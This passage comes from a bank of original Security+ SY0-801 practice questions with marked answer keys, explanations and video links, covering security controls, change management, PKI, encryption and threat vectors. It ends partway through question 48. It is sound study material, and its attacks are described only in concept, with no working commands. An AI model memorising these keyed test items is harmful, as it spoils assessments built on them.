# SY0-801 questions for review

251 original questions written against CompTIA's SY0-801 objectives. 80 link to a Professor Messer SY0-801 video. 171 link to the matching SY0-701 video, marked "SY0-701 stand-in", until Messer releases the SY0-801 lesson. Options appear in stored order; the site shuffles them for every session.

How they were checked: every question passed the site's content rules (four options, no answer that stands out by length or wording, no near-copy of an SY0-701 question or of another SY0-801 question). Independent reviewers then answered all 251 without the answer keys and agreed with every key. Ten pilot questions and 20 of the newer ones were revised after that review, to fix one technical error, one unclear stem, one repeated topic and one scenario that belonged to a different threat vector, and to remove answers that were too easy to spot.

Every objective has questions except 2.6, the AI objective added in SY0-801, which waits for Professor Messer's lessons. Within the other objectives, topics that are new in SY0-801 and not yet taught in any listed video are left for later. The bank has been live on cert900.com since December 14, 2026.

## Domain 1: General Security Concepts

### 1. Objective 1.1: Defense in Depth

A company protects its customer database with a perimeter firewall, network segmentation, host-based firewalls on the database servers, encryption at rest, and role-based access to individual tables. If an attacker gets past the perimeter firewall, the other measures still stand between the attacker and the data. Which security concept does this design apply?

- A. Security through obscurity
- B. Defense in depth **(correct)**
- C. Least privilege
- D. Non-repudiation

**Explanation:** Defense in depth layers several independent controls, so bypassing one of them does not expose the asset. The role-based table access applies least privilege, but that is only one of the layers; the design as a whole stacks controls so no single failure is enough.

Video: [Defense in Depth](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/defense-in-depth-sy0-801/)

### 2. Objective 1.1: Security Controls

A legacy controller on a factory floor cannot be patched because its vendor no longer supports it. Until it is replaced, the security team places it on its own VLAN and allows traffic only from one management workstation. Which control type does this isolation represent?

- A. Compensating **(correct)**
- B. Directive
- C. Corrective
- D. Deterrent

**Explanation:** A compensating control is an alternative measure used when the expected control, here a patch, cannot be applied; isolating the controller reduces the risk the missing patch leaves. Corrective controls restore systems after an incident, and nothing has happened yet in this scenario.

Video: [Security Controls](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/)

### 3. Objective 1.1: Authentication, Authorization, and Accounting

After users sign in to the company VPN, the VPN concentrator sends each session's start time, duration, and amount of data transferred to a central logging server. Which part of the AAA framework do these records support?

- A. Authentication
- B. Accounting **(correct)**
- C. Attestation
- D. Authorization

**Explanation:** Accounting records what authenticated users did, such as session times and data volumes, for auditing, reporting, and billing. Authorization decides what a user is allowed to reach after signing in; it grants or denies access but does not record usage.

Video: [Authentication, Authorization, and Accounting](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/authentication-authorization-and-accounting-sy0-801/)

### 4. Objective 1.1: Zero Trust

A company adopts Zero Trust principles. An employee whose laptop is already connected to the office network opens the internal finance application. How should the application handle this request?

- A. Verify the user and the device before granting this request **(correct)**
- B. Allow it, because the request comes from inside the network
- C. Allow it, because the laptop is a company-managed device
- D. Deny it until a firewall rule lists the laptop's IP address

**Explanation:** Zero Trust removes trust based on network location: every request is evaluated on identity, device health, and context, even when it starts inside the office. Trusting a request because it comes from the internal network is the perimeter model that Zero Trust replaces.

Video: [Zero Trust](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/zero-trust-sy0-801/)

### 5. Objective 1.2: Change Management

During an approved maintenance window, a team upgrades a web application. A minor defect appears after deployment, but the previous version cannot be restored because the database schema has already been migrated. The team fixes the defect with a small follow-up release instead. Which change management approach did the team use?

- A. Backout plan
- B. Standard operating procedure
- C. Impact analysis
- D. Fail forward **(correct)**

**Explanation:** Failing forward resolves a problem introduced by a change by moving ahead with a fix rather than returning to the old state. A backout plan restores the previous version, which the schema migration ruled out in this case.

Video: [Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/)

### 6. Objective 1.2: Change Management

Before approving a firewall rule change, the change advisory board asks which business units depend on the affected traffic and what would happen to them if the change caused an outage. Which part of the change process answers these questions?

- A. Maintenance window
- B. Version control
- C. Backout planning
- D. Impact analysis **(correct)**

**Explanation:** Impact analysis identifies who and what a change affects and what happens if it fails, and the board uses it to approve or reject the request. Backout planning describes how to undo the change; it does not identify who depends on the affected service.

Video: [Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/)

### 7. Objective 1.2: Technical Change Management

An administrator schedules a patch for a directory server. The change record lists three application servers that rely on the directory server for user sign-in and must be tested after the patch is applied. Which technical consideration does this part of the record address?

- A. Allow lists
- B. Legacy applications
- C. Dependencies **(correct)**
- D. Restricted activities

**Explanation:** Dependencies are the services and systems that rely on the one being changed, so they may need restarts or testing of their own. Legacy applications are older software that may not support a change, and nothing here suggests the application servers are unsupported.

Video: [Technical Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/)

### 8. Objective 1.3: Public Key Infrastructure

A company requires that copies of the keys needed to decrypt its encrypted business records be held by a trusted third party, so the records can still be recovered if an employee leaves or loses a key. Which practice is this?

- A. Key exchange
- B. Key stretching
- C. Key escrow **(correct)**
- D. Certificate pinning

**Explanation:** Key escrow stores copies of keys with a trusted party so encrypted data can be recovered when the original key holder is unavailable. Key stretching strengthens weak secrets such as passwords by running them through many rounds of hashing; it does not make a key recoverable.

Video: [Public Key Infrastructure](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/public-key-infrastructure-sy0-801/)

### 9. Objective 1.3: Certificates

A browser needs to confirm that a web server's certificate has not been revoked. It wants the status of that one certificate in real time instead of downloading the certificate authority's full list of revoked certificates. Which method does it use?

- A. Online Certificate Status Protocol **(correct)**
- B. Certificate revocation list
- C. Certificate transparency log
- D. Certificate pinning

**Explanation:** OCSP lets a client ask a responder for the status of a single certificate when it needs it. A certificate revocation list is the full list of revoked serial numbers that the client must download and search, which is what the browser wants to avoid here.

Video: [Certificates](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/)

### 10. Objective 1.3: Certificates

A company runs www.example.com, shop.example.com, and mail.example.com, and it plans to add more subdomains next year. It wants one certificate that covers all of them, including the ones it adds later. Which type of certificate should it request?

- A. Self-signed
- B. Root
- C. Wildcard **(correct)**
- D. Code signing

**Explanation:** A wildcard certificate for *.example.com covers any first-level subdomain, including ones created after it is issued. A self-signed certificate is not issued by a trusted certificate authority, so visitors' browsers would show warnings.

Video: [Certificates](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/)

### 11. Objective 1.3: Encrypting Data

A hospital wants each patient's row in its patient database encrypted with a separate key, so that a flaw exposing one row does not expose any other patient's data. Which level of encryption meets this requirement?

- A. Full disk
- B. Database
- C. Record **(correct)**
- D. Volume

**Explanation:** Record-level encryption protects individual rows, each with its own key, so exposing one does not expose the others. Database-level encryption protects the whole database with a shared key, so a flaw that reaches the decrypted data can expose every patient at once.

Video: [Encrypting Data](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/encrypting-data-sy0-801/)

### 12. Objective 1.3: Hashing and Digital Signatures

Two users chose the same password. An attacker who steals the password database finds that the stored hashes for the two accounts are different. What most likely explains the difference?

- A. The database used a different hash algorithm for each user
- B. Each password was encrypted with the user's public key
- C. Key escrow assigned each account its own recovery key
- D. A unique salt was added to each password before hashing **(correct)**

**Explanation:** A salt is random data added to each password before it is hashed, so identical passwords produce different hashes and precomputed rainbow tables stop working. Passwords are hashed rather than encrypted with public keys, because the system only needs to compare hashes, never to recover the original password.

Video: [Hashing and Digital Signatures](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/)

## Domain 2: Threats, Vulnerabilities & Attacks

### 13. Objective 2.1: Threat Intelligence

A security team subscribes to an automated service that delivers lists of known malicious IP addresses, domains, and file hashes, which its firewall and SIEM import several times a day. What is this service?

- A. A vulnerability scan
- B. A threat feed **(correct)**
- C. A penetration test
- D. A CVSS score

**Explanation:** A threat feed is a continuously updated stream of indicators, such as malicious IP addresses, domains, and file hashes, that security tools can ingest automatically. A vulnerability scan looks for weaknesses in your own systems; it does not supply information about outside attackers.

Video: [Threat Intelligence](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-intelligence-sy0-801/)

### 14. Objective 2.1: Analyzing Vulnerabilities

A vulnerability report lists CVE-2026-1234 with a CVSS base score of 9.8. What does the 9.8 tell the security team?

- A. The probability that the flaw is exploited this year
- B. How many of the company's systems are affected by it
- C. The severity of the vulnerability on a 0 to 10 scale **(correct)**
- D. The year in which the flaw was first publicly reported

**Explanation:** The Common Vulnerability Scoring System rates a vulnerability's severity from 0 to 10, based on factors such as how it can be exploited and what it affects; 9.8 is critical. Neither the CVE identifier nor the base score says how many of your own systems are affected; you learn that from your inventory and scans.

Video: [Analyzing Vulnerabilities](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/)

### 15. Objective 2.1: Analyzing Vulnerabilities

A team has time to fix one of two vulnerabilities this week, and both have the same CVSS base score. One is on an internet-facing web server with a public exploit available. The other is on an isolated lab server with no known exploit. Which should the team fix first?

- A. The lab server, because isolated systems receive fewer routine security checks
- B. The lab server, because a flaw with no known exploit could be an unpatched zero-day
- C. Either one, because the CVSS base score already reflects each system's exposure
- D. The web server, because exposure and a public exploit make an attack more likely **(correct)**

**Explanation:** Prioritization weighs the likelihood of exploitation and the impact, not only the base score, and an exposed system with a working public exploit is far more likely to be attacked. The base score describes the flaw in general; it does not reflect how exposed each of your systems is.

Video: [Analyzing Vulnerabilities](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/)

### 16. Objective 2.2: Threat Actors

An attacker with little technical knowledge downloads a ready-made exploit kit and runs it against a list of websites, mainly to see what happens. Which threat actor and motivation best fit this attacker?

- A. Unskilled attacker motivated by curiosity **(correct)**
- B. State-sponsored actor motivated by espionage
- C. Organized crime motivated by financial gain
- D. Hacktivist motivated by ideology

**Explanation:** An unskilled attacker relies on tools that others built and has few resources, and general curiosity is one of the motivations CompTIA lists. A hacktivist picks targets to advance a cause, and nothing here points to a cause or a deliberately chosen target.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 17. Objective 2.2: Threat Actors

Shortly before leaving for a job at a competitor, an employee copies the company's customer list to a personal cloud storage account. Which threat actor carried out this act?

- A. Accidental threat actor
- B. Hacktivist
- C. Competitor
- D. Insider **(correct)**

**Explanation:** An insider is someone with legitimate access who misuses it, as this employee did with data they were trusted to handle. The competitor may benefit from the list, but the employee took it, and the copy was deliberate, so this is not an accidental threat actor.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 18. Objective 2.3: Advanced Persistent Threats

Investigators find that an attacker has had quiet access to a defense contractor's network for 14 months, moving slowly between systems and copying design documents a few at a time. Which term best describes this threat?

- A. Advanced persistent threat **(correct)**
- B. Unskilled attacker
- C. Watering hole attack
- D. Ransomware outbreak

**Explanation:** An advanced persistent threat is a well-resourced attacker, often state-sponsored, that keeps long-term, hidden access to a target in order to steal information. Ransomware is loud by design, because it needs the victim to notice the attack and pay.

Video: [Advanced Persistent Threats](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/advanced-persistent-threats-sy0-801/)

### 19. Objective 2.3: Message Threat Vectors

Employees receive text messages that appear to come from the IT help desk. Each message asks the employee to confirm their password on a linked page before their account is locked. Which threat vector category does this attack use?

- A. Image-based
- B. Attachment-based
- C. Message-based **(correct)**
- D. Network-based

**Explanation:** Text messages are a message-based vector, and phishing sent this way is often called smishing. The attack relies only on the message text and a link; no image or attached file is involved.

Video: [Message Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/message-threat-vectors-sy0-801/)

### 20. Objective 2.3: Image Threat Vectors

Someone places stickers with QR codes over the official codes on a city's parking meters. Drivers who scan them reach a convincing payment page that collects their card details. Which threat vector does this attack use?

- A. Image-based **(correct)**
- B. Network-based
- C. Signal-based
- D. Attachment-based

**Explanation:** QR codes are an image-based vector: the malicious link is hidden in an image that people cannot read before they scan it, an attack often called quishing. Signal-based vectors such as NFC and Bluetooth rely on radio communication, and scanning a printed code involves none.

Video: [Image Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/image-threat-vectors-sy0-801/)

### 21. Objective 2.3: Image Threat Vectors

A user visits a website that shows what looks like a CAPTCHA check. To prove they are human, the page tells them to press Windows+R, paste text it has already copied to the clipboard, and press Enter. What is the most likely purpose of this page?

- A. To capture the password the user types for the site
- B. To confirm that the visitor is not an automated bot
- C. To check that the browser accepts the site's cookies
- D. To get the user to run an attacker's command on their computer **(correct)**

**Explanation:** Fake CAPTCHA pages borrow the look of a familiar check to persuade users to paste and run a command, which then installs malware with the user's own privileges. A real CAPTCHA never asks the user to run anything on their computer.

Video: [Image Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/image-threat-vectors-sy0-801/)

### 22. Objective 2.3: Attachment Threat Vectors

An accounts payable clerk receives an email with an invoice attached as a Word document. When opened, the document asks the clerk to select Enable Content to display the invoice correctly. What is the most likely risk?

- A. Embedded macros that run code once they are allowed **(correct)**
- B. A tracking image that reports when the file is opened
- C. Hidden text that changes the invoice's bank details
- D. A hidden link that leads to a fake sign-in page

**Explanation:** Enable Content turns on macros, and attackers embed macros in documents so their code runs as soon as the user allows it, often to download malware. Microsoft Office blocks macros in files downloaded from the internet by default for this reason.

Video: [Attachment Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/attachment-threat-vectors-sy0-801/)

## Domain 1: General Security Concepts

### 23. Objective 1.1: Security Controls

A company's data handling standard requires employees to save customer files only to an encrypted department share. Nothing on the workstations stops them from saving the files somewhere else. Which control type does this requirement represent?

- A. Directive **(correct)**
- B. Preventive
- C. Compensating
- D. Deterrent

**Explanation:** A directive control tells people what they must do and depends on them following it, as this standard does. Preventive would fit only if a technical setting stopped employees from saving the files anywhere else, and nothing on these workstations does that.

Video: [Security Controls](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/)

### 24. Objective 1.1: Security Controls

Before the sign-in prompt appears, every company server displays a screen warning that all activity is monitored and that unauthorized users will be prosecuted. The screen itself blocks nothing and records nothing. Which control category and type best describe this screen?

- A. Physical, preventive
- B. Technical, deterrent **(correct)**
- C. Managerial, directive
- D. Operational, detective

**Explanation:** The screen is a deterrent because it discourages intruders by making the consequences clear, and it is technical because the systems themselves display it. Managerial, directive would describe a written policy that tells employees what they must do, not a warning the servers show to discourage intruders.

Video: [Security Controls](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/)

### 25. Objective 1.1: Security Controls

A data center installs a clean-agent fire suppression system. When its sensors detect a fire, it releases the agent into the room to put the fire out and limit damage to the equipment. Which control category and type best describe the suppression system?

- A. Physical, corrective **(correct)**
- B. Managerial, compensating
- C. Operational, preventive
- D. Technical, detective

**Explanation:** Fire suppression is a physical and environmental control, and it is corrective because it acts after a fire starts to stop it and limit the damage. The sensors do detect the fire, but the system exists to respond to it, and it is not a technical control, so Technical, detective does not describe it.

Video: [Security Controls](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/)

### 26. Objective 1.1: Security Controls

A network sensor has been configured to alert analysts whenever it sees traffic that matches known attack signatures. The team now reconfigures it to drop that traffic before it reaches the servers. How does this change the sensor's control type?

- A. From detective to preventive **(correct)**
- B. From deterrent to detective
- C. From preventive to corrective
- D. From directive to preventive

**Explanation:** Raising an alert about an attack that is already under way is detective, and blocking the traffic so the attack never reaches its target is preventive. From preventive to corrective is wrong on both counts: the sensor was not blocking anything before the change, and corrective controls restore systems after an incident.

Video: [Security Controls](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/)

### 27. Objective 1.1: The CIA Triad

A city water utility posts its daily water quality test results on a public website for anyone to read. Its security plan focuses on making sure no one can change the published values without authorization. Which security goal does this plan mainly address?

- A. Integrity **(correct)**
- B. Availability
- C. Confidentiality
- D. Non-repudiation

**Explanation:** Integrity means data stays accurate and only authorized people can change it, which is what the utility needs for its published results. Confidentiality is not the goal here, because the results are public and anyone is meant to read them.

Video: [The CIA Triad](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/the-cia-triad-sy0-801/)

### 28. Objective 1.1: Authentication, Authorization, and Accounting

An engineer's account exists and already has permission to use the build server. Her sign-in fails because the one-time code she enters from her authenticator app has expired. Which part of the AAA framework rejected her request?

- A. Attestation
- B. Authentication **(correct)**
- C. Authorization
- D. Accounting

**Explanation:** Authentication proves that a user is who they claim to be, and the expired code means she did not complete that proof. Authorization decides what a user may reach only after authentication succeeds, and her permission to the build server was never the problem.

Video: [Authentication, Authorization, and Accounting](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/authentication-authorization-and-accounting-sy0-801/)

### 29. Objective 1.1: Non-repudiation

A software publisher lists a SHA-256 hash next to each download so customers can confirm the file arrived intact. An analyst points out that an attacker who replaced a file on the site could replace its hash as well. What should the publisher add to prove that each file came from the publisher?

- A. A digital signature made with the publisher's private key **(correct)**
- B. Encryption of each file with the publisher's public key
- C. A salt added to each file before it is hashed
- D. A SHA-512 hash in place of the SHA-256 hash

**Explanation:** A digital signature is made with a private key that only the publisher holds, so a valid signature proves where the file came from as well as its integrity, which a hash alone cannot do. A SHA-512 hash in place of the SHA-256 hash is longer, but an attacker who controls the site can replace it as easily as the original.

Video: [Non-repudiation](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/non-repudiation-sy0-801/)

### 30. Objective 1.1: Zero Trust

Help desk technicians sign in with domain administrator accounts for all of their work, including email and web browsing. If a technician opens a malicious attachment, the malware runs with full domain rights. Which change best addresses this risk?

- A. Give each technician a standard account for daily work and an admin account for admin tasks **(correct)**
- B. Add multifactor authentication to the domain administrator accounts
- C. Send all actions taken by domain administrators to a central log
- D. Require technicians to change their admin passwords every 30 days

**Explanation:** Least privilege means working with the minimum rights a task needs, so email and browsing belong in a standard account and the admin account is used only for administrative work. Adding multifactor authentication to the domain administrator accounts makes them harder to steal, but malware opened by a signed-in technician still runs with full domain rights.

Video: [Zero Trust](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/zero-trust-sy0-801/)

### 31. Objective 1.2: Change Management

A change request will move the company's VPN to a new provider. Before the change advisory board meets, the change manager asks the heads of sales, support, and finance, whose staff use the VPN every day, to review the timing and raise any concerns. Which part of the change process is the manager handling?

- A. Planning the backout
- B. Assigning ownership
- C. Involving stakeholders **(correct)**
- D. Reviewing test results

**Explanation:** Stakeholders are the people and groups a change affects, and they should have a say before approval because the change may disrupt their work. Assigning ownership makes one person accountable for the change itself; it does not give the departments that depend on the VPN a voice in it.

Video: [Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/)

### 32. Objective 1.2: Change Management

A change advisory board reviews a request to apply a vendor patch to the company's ERP system. The request names an owner and includes an impact analysis and a backout plan, but the patch has only been installed on the vendor's demonstration system. What should the board ask for before approving the change?

- A. Written approval from every user of the ERP system
- B. Results from testing the patch in an environment that mirrors production **(correct)**
- C. A shorter maintenance window so users are affected for less time
- D. A plan to fail forward instead of the backout plan

**Explanation:** The board approves changes based on evidence that they will work, and test results from a sandbox that matches production show how the patch behaves on the company's own configuration. Written approval from every user of the ERP system is not part of the process; affected groups take part as stakeholders, and the board makes the decision.

Video: [Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/)

### 33. Objective 1.2: Change Management

During an overnight maintenance window, a load balancer upgrade fails and the device stops passing traffic. The change plan says to reinstall the previous version and reload the saved configuration, but no one saved a copy of the configuration before the work began. Which part of the change was incomplete?

- A. The stakeholder review
- B. The maintenance window
- C. The impact analysis
- D. The backout plan **(correct)**

**Explanation:** A backout plan has to include everything needed to return to the previous state, and a configuration backup taken before the change is part of that. The impact analysis estimates what the change could affect, and even a thorough one would not have produced a copy of the old configuration to reload.

Video: [Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/)

### 34. Objective 1.2: Technical Change Management

A retailer's point-of-sale terminals run only executables whose file hashes appear on an application allow list. A change will update the payment application to a new version next week. What must the change plan include for the updated application to run?

- A. Restart each terminal before installing the update
- B. Add the new version's file hash to the allow list **(correct)**
- C. Turn off the allow list for the maintenance window
- D. Remove the old version's file hash from the deny list

**Explanation:** An allow list permits only the applications on it, and a new version has a different file hash, so the terminals block it until the change adds that hash. Turning off the allow list for the maintenance window lowers security without solving anything, because the new version is blocked again as soon as the list is back on.

Video: [Technical Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/)

### 35. Objective 1.2: Technical Change Management

A technician is approved to replace a failed power supply in a core switch during tonight's maintenance window. On site, she sees that the switch firmware is two versions behind and wants to upgrade it too, since the switch will already be down. What should she do?

- A. Upgrade the firmware and add a note about it to the change record afterward
- B. Ask the network manager by phone and upgrade the firmware if the manager agrees
- C. Replace only the power supply and submit a separate request for the upgrade **(correct)**
- D. Upgrade the firmware, because it is a security improvement on the same switch

**Explanation:** An approved change covers only the work it describes, and anything outside that scope is a restricted activity until it goes through its own review and approval. Upgrading the firmware and adding a note to the change record afterward still skips the impact analysis, testing, and backout planning that approval requires.

Video: [Technical Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/)

### 36. Objective 1.2: Technical Change Management

A billing application from a vendor that went out of business still runs on an old server. After every patch, its three services must be restarted in a specific order or billing fails, and only one senior administrator knows that order. What should the team do before the next change?

- A. Document the restart order in the server's operating procedures **(correct)**
- B. Remove the server from the patch schedule until it is replaced
- C. Restart the whole server in place of the individual services
- D. Make that administrator the owner of every change to the server

**Explanation:** Legacy applications often depend on knowledge that few people hold, so the change process should record how they behave and keep the procedures up to date. Making that administrator the owner of every change to the server leaves the knowledge with one person, and the restart still fails whenever that person is unavailable.

Video: [Technical Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/)

### 37. Objective 1.2: Technical Change Management

For years, administrators have edited a web server's configuration files by hand. When a recent edit breaks the site, no one can tell which lines changed, who changed them, or what the earlier values were. Which practice would let the team compare earlier copies and restore the last working configuration?

- A. Impact analysis
- B. Version control **(correct)**
- C. Updating network diagrams
- D. A maintenance window

**Explanation:** Version control keeps every revision of a file along with who made it and when, so the team can compare copies and roll back to a known good one. Updating network diagrams keeps documentation accurate after a change, but diagrams do not record the contents of configuration files.

Video: [Technical Change Management](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/)

### 38. Objective 1.3: Public Key Infrastructure

A company must encrypt about 40 TB of backup data every night before it is copied to an offsite facility, and the job has to finish within a few hours. Which approach best fits this requirement?

- A. Symmetric encryption with AES **(correct)**
- B. Asymmetric encryption with RSA
- C. Asymmetric encryption with ECC
- D. Diffie-Hellman key exchange

**Explanation:** Symmetric algorithms such as AES are fast and suit bulk data, which is why they are used to encrypt large volumes such as nightly backups. Asymmetric encryption with RSA or ECC is far slower and is used for small items such as key exchange and digital signatures, not for terabytes of data.

Video: [Public Key Infrastructure](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/public-key-infrastructure-sy0-801/)

### 39. Objective 1.3: Certificates

A company's customer portal uses a certificate issued by the company's internal certificate authority. Employees' managed laptops open the portal without warnings, but customers' browsers show a certificate error. What should the company do so customers can connect without warnings?

- A. Publish the internal authority's revocation list on the internet
- B. Get the portal's certificate from a third-party certificate authority **(correct)**
- C. Issue a wildcard certificate for the portal from the internal authority
- D. Replace the certificate with a self-signed certificate for the portal

**Explanation:** Browsers and operating systems ship with the root certificates of public third-party CAs, so a certificate from one of them chains to a root of trust that customers' devices already have. The managed laptops trust the internal CA only because the company installed its root certificate on them, and a self-signed certificate would fail on customers' devices for the same reason.

Video: [Certificates](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/)

### 40. Objective 1.3: Certificates

An administrator is requesting a TLS certificate for a new web server from a public certificate authority. She generates a key pair on the server and then creates a certificate signing request. What does the request send to the certificate authority?

- A. The private key, signed with the server's public key
- B. The private key and the server's identifying details
- C. Both keys, encrypted with the CA's public key
- D. The public key and the server's identifying details **(correct)**

**Explanation:** A CSR carries the public key and identifying details such as the domain name, and the CA signs them to create the certificate. The private key never leaves the server, because anyone who held it could impersonate the site, so sending both keys to the CA, even encrypted, defeats the purpose of the key pair.

Video: [Certificates](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/)

### 41. Objective 1.3: Certificates

A CA revokes a web server's certificate after the server's private key is stolen. A custom client application keeps connecting to the server without any warning, because it checks only that the certificate is within its validity dates and carries a valid CA signature. What is the client failing to do?

- A. Confirm that the certificate chains to a trusted root
- B. Compare the certificate's hash with the server's private key
- C. Check the certificate's status through a CRL or OCSP **(correct)**
- D. Verify that the certificate's key length meets policy

**Explanation:** Revocation cancels a certificate before it expires, and a client learns about it only by checking a certificate revocation list or asking an OCSP responder. A revoked certificate still carries a valid CA signature and still chains to a trusted root, so confirming the chain does not catch the revocation.

Video: [Certificates](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/)

### 42. Objective 1.3: Encrypting Data

Several lab technicians share one workstation that already uses full disk encryption. A researcher wants her research documents to stay unreadable to the other technicians while they are signed in to the same running system. Which type of encryption meets this need?

- A. File-level encryption **(correct)**
- B. Partition encryption
- C. Transport encryption
- D. Volume encryption

**Explanation:** File-level encryption protects individual files with a key tied to the user, so they stay encrypted while the system is running and other people are signed in. Volume encryption, like full disk encryption, protects data when the device is off or stolen, but once the system starts and unlocks the volume, its contents are readable to anyone with file permissions.

Video: [Encrypting Data](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/encrypting-data-sy0-801/)

### 43. Objective 1.3: Encrypting Data

A company's customer database uses database-level encryption, and its servers use full disk encryption. During a test, an analyst captures packets between the web application and the database server and reads customer names in the captured queries. What should the company add?

- A. Hashing of customer names before they are stored
- B. Full disk encryption on the web application server
- C. Encryption of the connection between the two servers **(correct)**
- D. A longer key for the database-level encryption

**Explanation:** Database and full disk encryption protect data at rest, but these queries cross the network in cleartext, so the connection needs transport encryption such as TLS. A longer key for the database-level encryption makes stored data harder to attack, but it does nothing for queries that travel between the servers unencrypted.

Video: [Encrypting Data](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/encrypting-data-sy0-801/)

### 44. Objective 1.3: Encrypting Data

An audit of a site-to-site VPN finds that it encrypts traffic with AES using 256-bit keys and authenticates the two peers with RSA using 1024-bit keys. Which setting should the auditor flag as weak?

- A. The 256-bit AES keys
- B. Both, since each key should use 4096 bits
- C. The 1024-bit RSA keys **(correct)**
- D. Neither, since both keys exceed 128 bits

**Explanation:** Asymmetric algorithms such as RSA need much longer keys than symmetric ones for similar strength, and 1024-bit RSA is now too short, with 2048 bits the usual minimum. The 256-bit AES keys are strong; comparing them with the RSA key by bit count alone is misleading, because the two algorithms work in different ways.

Video: [Encrypting Data](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/encrypting-data-sy0-801/)

### 45. Objective 1.3: Key Exchange

An administrator emails a partner an encrypted ZIP archive of contract drafts. The partner needs the password that decrypts the archive. How should the administrator deliver that password?

- A. Encrypted with the administrator's own private key
- B. In the subject line of the email that carries the file
- C. In a second email sent right after the first one
- D. By phone or another channel separate from the email **(correct)**

**Explanation:** Sending the key through a separate channel is an out-of-band key exchange, so someone who intercepts the email does not also get the password. A second email sent right after the first one travels the same path, so anyone reading the first message can read the password too.

Video: [Key Exchange](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/key-exchange-sy0-801/)

### 46. Objective 1.3: Hashing and Digital Signatures

A purchasing clerk receives a digitally signed email asking her to change a supplier's bank details. Her email client reports that the signature is not valid. What does this result indicate?

- A. The message was encrypted with the wrong recipient's public key
- B. The message was changed or not signed with the sender's private key **(correct)**
- C. The clerk's private key has expired and must be renewed
- D. The message was read by someone else while it was in transit

**Explanation:** Verification uses the sender's public key to check a hash that the sender's private key signed, so a failure means the content changed after signing or the claimed sender did not sign it. A signature provides integrity and proof of origin, not confidentiality, so it cannot reveal whether someone else read the message in transit.

Video: [Hashing and Digital Signatures](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/)

### 47. Objective 1.3: Hashing and Digital Signatures

A developer stores each user's random salt in the same database row as that user's password hash. A reviewer worries that an attacker who steals the table will also get every salt. How should the team respond to this concern?

- A. Salts need to be unique, not secret, so storing them with the hashes is normal **(correct)**
- B. Use one shared salt for all users so only a single value needs protecting
- C. Hash each salt with SHA-256 before storing it, so attackers cannot read it
- D. Salted hashes cannot be cracked, so where the salts are stored does not matter

**Explanation:** A salt only has to be unique for each password: it makes identical passwords hash differently and makes precomputed tables useless, even when the attacker can read it. The claim that salted hashes cannot be cracked is wrong, because an attacker can still guess passwords one account at a time, which is why strong passwords still matter.

Video: [Hashing and Digital Signatures](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/)

### 48. Objective 1.3: Obfuscation

An online store wants its order database to hold no card numbers at all, so a breach of that database exposes nothing an attacker could charge. The payment processor must still be able to charge returning customers' cards. Which technique meets both goals?

- A. Tokenization **(correct)**
- B. Hashing
- C. Symmetric encryption
- D. Data masking

